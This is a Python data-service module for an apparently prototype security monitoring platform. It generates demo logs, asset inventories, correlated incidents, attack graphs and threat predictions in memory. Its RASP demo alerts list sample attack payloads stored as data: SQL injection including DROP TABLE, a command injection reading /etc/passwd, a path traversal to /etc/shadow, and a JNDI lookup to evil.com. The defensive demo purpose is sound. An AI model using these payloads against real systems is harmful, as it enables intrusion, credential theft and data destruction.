"""
ONGC Cybersecurity Platform - Data Service
============================================
In-memory data management service that generates demo data
and provides query/filter capabilities without requiring
a running database. Used for prototype demonstration.
"""

import sys
import os
from datetime import datetime, timedelta
from typing import List, Dict, Any, Optional
from collections import defaultdict

# Project root for imports
PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))
sys.path.insert(0, PROJECT_ROOT)


class DataStore:
    """In-memory data store for the prototype."""

    def __init__(self):
        self.logs: List[Dict] = []
        self.incidents: List[Dict] = []
        self.assets: List[Dict] = []
        self.rasp_alerts: List[Dict] = []
        self.predictions: List[Dict] = []
        self.correlation_rules: List[Dict] = []
        self.attack_graph: Dict = {"nodes": [], "edges": [], "scenarios": []}
        self.initialized = False


# Singleton data store
data_store = DataStore()


async def initialize_demo_data():
    """Generate all demo data for the prototype."""
    if data_store.initialized:
        return

    from simulators.log_simulator import (
        generate_batch_logs, ALL_ASSETS, USERS,
    )
    from simulators.attack_scenarios import generate_all_scenarios, SCENARIOS
    from correlation_engine.engine import CorrelationEngine
    from attack_graph.graph_builder import AttackGraphBuilder
    from ai_engine.predictor import ThreatPredictor

    # ── Generate random background logs ──────────────────────────
    background_logs = generate_batch_logs(count=200, time_range_hours=24)
    data_store.logs.extend(background_logs)

    # ── Generate attack scenario logs ────────────────────────────
    scenario_logs = generate_all_scenarios(
        base_time=datetime.utcnow() - timedelta(hours=3)
    )
    data_store.logs.extend(scenario_logs)

    # Sort all logs by timestamp
    data_store.logs.sort(key=lambda x: x.get("timestamp", ""))

    # ── Generate asset inventory ─────────────────────────────────
    import uuid
    for name, info in ALL_ASSETS.items():
        data_store.assets.append({
            "id": str(uuid.uuid4()),
            "hostname": name,
            "ip_address": info["ip"],
            "asset_type": info["type"],
            "zone": info["zone"],
            "criticality": _get_criticality(info["type"]),
            "os_info": _get_os(info["type"]),
            "location": "ONGC Mumbai Refinery" if info["zone"] == "OT" else "ONGC Corporate HQ",
            "description": f"{info['type'].replace('_', ' ').title()} - {name}",
            "risk_score": 0.0,
            "connected_assets": [],
            "is_active": True,
        })

    # ── Run correlation engine ───────────────────────────────────
    engine = CorrelationEngine()
    engine.ingest_batch(data_store.logs)
    detected_incidents = engine.correlate()
    data_store.incidents = detected_incidents

    # Update asset risk scores based on incidents
    _update_asset_risk_scores()

    # ── Build attack graphs ──────────────────────────────────────
    builder = AttackGraphBuilder()
    if detected_incidents:
        data_store.attack_graph = builder.build_from_incidents(detected_incidents)
    # Also add network topology
    topology = builder.build_asset_graph()
    # Merge topology nodes with attack graph
    existing_ids = {n["id"] for n in data_store.attack_graph.get("nodes", [])}
    for node in topology.get("nodes", []):
        if node["id"] not in existing_ids:
            data_store.attack_graph["nodes"].append(node)
    data_store.attack_graph["edges"].extend(topology.get("edges", []))

    # ── Generate AI predictions ──────────────────────────────────
    try:
        predictor = ThreatPredictor()
        if not predictor.load_model():
            predictor.train()
            predictor.save_model()

        for incident in detected_incidents:
            events = incident.get("events", [])
            if events:
                prediction = predictor.predict(events)
                pred_record = {
                    "id": str(uuid.uuid4()),
                    "incident_id": incident.get("id"),
                    "timestamp": datetime.utcnow().isoformat(),
                    "predictions": prediction.get("predictions", {}),
                    "top_prediction": prediction.get("top_prediction", "unknown"),
                    "confidence": prediction.get("confidence", 0.0),
                    "model_version": prediction.get("model_version", "1.0"),
                    "recommended_action": prediction.get("recommended_action", ""),
                    "anomaly_score": prediction.get("anomaly_score", 0.0),
                    "is_anomaly": prediction.get("is_anomaly", False),
                }
                data_store.predictions.append(pred_record)

                # Update incident with prediction
                incident["predicted_next_step"] = prediction.get("recommended_action", "")
    except Exception as e:
        import traceback
        log_path = os.path.join(PROJECT_ROOT, "backend", "prediction_error.log")
        with open(log_path, "w") as err_f:
            traceback.print_exc(file=err_f)
        print(f"AI prediction deferred: {e}")

    # ── Generate RASP demo alerts ────────────────────────────────
    _generate_rasp_demo_alerts()

    # ── Store correlation rules ──────────────────────────────────
    from correlation_engine.engine import CORRELATION_RULES
    import uuid as uuid_mod
    for rule in CORRELATION_RULES:
        data_store.correlation_rules.append({
            "id": str(uuid_mod.uuid4()),
            **rule,
        })

    data_store.initialized = True
    print(f"[INIT] Demo data: {len(data_store.logs)} logs, {len(data_store.incidents)} incidents, "
          f"{len(data_store.assets)} assets, {len(data_store.predictions)} predictions")


def _update_asset_risk_scores():
    """Update asset risk scores based on incident data."""
    asset_scores = defaultdict(float)
    for incident in data_store.incidents:
        risk = incident.get("risk_score", 0)
        for asset_name in incident.get("affected_assets", []):
            asset_scores[asset_name] += risk

    for asset in data_store.assets:
        hostname = asset["hostname"]
        if hostname in asset_scores:
            asset["risk_score"] = min(100.0, round(asset_scores[hostname], 1))


def _generate_rasp_demo_alerts():
    """Generate demo RASP alerts."""
    import uuid
    import random as _random
    try:
        from faker import Faker
        fake = Faker()
    except ImportError:
        class _FakeFallback:
            def ipv4_public(self):
                return f"{_random.randint(1,223)}.{_random.randint(0,255)}.{_random.randint(0,255)}.{_random.randint(1,254)}"
            def user_agent(self):
                return _random.choice([
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
                    "Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0",
                    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
                ])
        fake = _FakeFallback()

    rasp_events = [
        ("sql_injection", "critical", "' OR 1=1 --", "/api/v1/users?id="),
        ("sql_injection", "critical", "' UNION SELECT * FROM credentials --", "/api/v1/login"),
        ("command_injection", "critical", "; cat /etc/passwd", "/api/v1/export?file="),
        ("path_traversal", "high", "../../etc/shadow", "/api/v1/files/"),
        ("rce", "critical", "${jndi:ldap://evil.com/a}", "/api/v1/log"),
        ("deserialization", "high", "rO0ABXNyABFqYXZhLmxhbmc=", "/api/v1/import"),
        ("unauthorized_api", "high", "Access without valid token", "/admin/config"),
        ("sql_injection", "critical", "'; DROP TABLE users; --", "/api/v1/search?q="),
    ]

    for attack_type, severity, payload, endpoint in rasp_events:
        data_store.rasp_alerts.append({
            "id": str(uuid.uuid4()),
            "timestamp": (datetime.utcnow() - timedelta(hours=random_hours())).isoformat(),
            "attack_type": attack_type,
            "severity": severity,
            "source_ip": fake.ipv4_public(),
            "target_endpoint": endpoint,
            "payload": payload,
            "blocked": True,
            "username": None,
            "user_agent": fake.user_agent(),
            "request_method": "GET" if "?" in endpoint else "POST",
            "response_code": 403,
            "details": {"matched_rule": f"RASP-{attack_type.upper()}"},
            "fed_to_correlator": True,
        })


def random_hours():
    import random
    return random.uniform(0.1, 12)


def _get_criticality(asset_type: str) -> str:
    """Determine asset criticality based on type."""
    critical_types = {"plc", "scada_server", "relay", "ied", "rtu"}
    high_types = {"domain_controller", "engineering_workstation", "historian", "hmi"}
    if asset_type in critical_types:
        return "critical"
    if asset_type in high_types:
        return "high"
    return "medium"


def _get_os(asset_type: str) -> str:
    """Determine likely OS for an asset type."""
    linux_types = {"web_server", "firewall", "router"}
    ot_types = {"plc", "rtu", "relay", "ied"}
    if asset_type in linux_types:
        return "Linux (Ubuntu 22.04)"
    if asset_type in ot_types:
        return "Proprietary RTOS / Firmware"
    if "hmi" in asset_type:
        return "Windows 10 LTSC"
    return "Windows Server 2022"
